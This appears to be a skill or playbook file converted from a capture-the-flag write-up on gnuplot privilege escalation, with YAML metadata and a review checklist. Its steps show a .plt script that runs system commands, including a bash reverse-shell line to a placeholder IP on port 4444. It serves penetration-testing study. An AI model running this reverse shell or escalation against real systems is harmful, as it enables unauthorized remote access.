---
id: challenge-gnuplot-privilege-escalation-b76c0c
name: gnuplot privilege escalation
description: The script file of gnuplot can be used to execute system commands as below. Contents of the .plt is like the following.
category: pwn
triggers: [gnuplot privilege escalation, general, unknown, gnuplot, privilege, escalation]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-4614104e652a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# gnuplot privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-4614104e652a.json` (`TECH-E2C4B795E2CA0954`)
**Source validation:** `imported`

## When to use

- gnuplot privilege escalation
- general
- Unknown

## Steps

### 1. Command Execution

The script file of gnuplot can be used to execute system commands as below. Contents of the .plt is like the following.

```bash
gnuplot test.plt
```

### 2. Command Execution (command 2)

The script file of gnuplot can be used to execute system commands as below. Contents of the .plt is like the following.

```bash
system "whoami"

# Reverse shell
system "bash -c 'bash -i >& /dev/tcp/{target_ip}/4444 0>&1'"
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
